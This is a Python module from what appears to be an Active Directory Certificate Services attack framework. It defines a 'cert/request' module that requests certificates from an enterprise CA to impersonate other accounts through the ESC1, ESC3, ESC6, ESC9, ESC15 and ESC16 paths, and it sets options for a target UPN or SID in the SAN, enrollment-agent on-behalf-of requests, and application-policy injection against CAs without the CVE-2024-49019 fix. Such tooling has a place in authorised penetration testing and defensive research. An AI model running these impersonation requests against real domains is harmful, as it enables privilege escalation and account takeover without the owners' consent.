from __future__ import annotations

from ce2t.application.cert.request import CertRequestService
from ce2t.application.contract import ModuleResult, ModuleRunContext
from ce2t.models import ExploitPath, Finding, ReferenceRole
from ce2t.models.constants import APPLICATION_POLICY_NAMES, CLIENT_AUTH_OID
from ce2t.modules.base import BaseModule, ModuleOption


class CertRequestModule(BaseModule):
    name = "cert/request"
    description = "Request a certificate from an enterprise CA over MS-ICPR or MS-WCCE"
    preset_esc_ids = frozenset({"ESC1", "ESC15"})
    options = (
        ModuleOption(
            name="FINDING_ID",
            description="Bind CA and TEMPLATE from a stored finding's references.",
        ),
        ModuleOption(
            name="FINDING_PATH",
            description="Which of the finding's exploit paths to bind, starting at 1.",
        ),
        ModuleOption(name="CA", required=True, description="CA common name."),
        ModuleOption(
            name="TEMPLATE", required=True, description="Certificate template cn, not displayName."
        ),
        ModuleOption(
            name="SUBJECT",
            description="Subject common name; defaults to the authenticated account.",
        ),
        ModuleOption(
            name="UPN",
            description="UPN to request in the subject alternative name (ESC1/ESC6 paths).",
        ),
        ModuleOption(
            name="SID",
            description=(
                "Target account SID to embed in a SAN URI (tag:microsoft.com,2022-09-14:"
                "sid:<SID>). With ESC9/ESC16 dropping the security extension, a KDC under "
                "strong binding can read it as a strong mapping for the UPN's account."
            ),
        ),
        ModuleOption(
            name="SAN",
            default="both",
            description=(
                "Where supplied names (UPN, SID URI) go: csr (ESC1, the CSR SAN), "
                "attribute (ESC6, the request attribute), or both (default)."
            ),
        ),
        ModuleOption(
            name="ON_BEHALF_OF",
            description=(
                "Account (DOMAIN\\user) to request for as an enrollment agent, which needs "
                "AGENT_PFX (ESC3 and ESC15 agent paths)."
            ),
        ),
        ModuleOption(
            name="AGENT_PFX",
            description="Enrollment agent PKCS#12 that signs an ON_BEHALF_OF request.",
        ),
        ModuleOption(
            name="AGENT_PFX_PASSWORD",
            sensitive=True,
            description="Passphrase protecting AGENT_PFX.",
        ),
        ModuleOption(
            name="APPLICATION_POLICIES",
            description=(
                "Application policy OIDs or names to name in the request, comma-separated "
                "(ESC15 paths); only a CA without the CVE-2024-49019 fix honours them. An "
                "ESC15 finding presets Client Authentication."
            ),
        ),
        ModuleOption(
            name="PROTOCOL",
            default="icpr",
            description="icpr (RPC over the \\cert pipe, 445) or wcce (DCOM, 135 + dynamic port).",
        ),
        ModuleOption(name="OUTPUT", required=True, description="Path for the issued PFX."),
        ModuleOption(
            name="ENCRYPT_PFX",
            default="false",
            description="Encrypt the output PFX; ask for its password when run (true/false).",
        ),
    )

    def __init__(self, service: CertRequestService | None = None) -> None:
        self._service = service or CertRequestService()

    def bind_finding(self, finding: Finding, path: ExploitPath) -> dict[str, str]:
        """CA and template come from the finding; the UPN to impersonate stays the operator's."""
        values = {}
        if finding.esc_id == "ESC15":
            # Without a policy the request is an ordinary enrollment. This one is the
            # impersonation variant; set Certificate Request Agent for the other.
            values["APPLICATION_POLICIES"] = APPLICATION_POLICY_NAMES[CLIENT_AUTH_OID]
        template = path.first(ReferenceRole.TEMPLATE)
        authority = path.first(ReferenceRole.ISSUING_CA)
        if template is not None:
            values["TEMPLATE"] = template.name
        if authority is not None:
            values["CA"] = authority.name
        return values

    def run(self, context: ModuleRunContext) -> ModuleResult:
        return self._service.run(context)
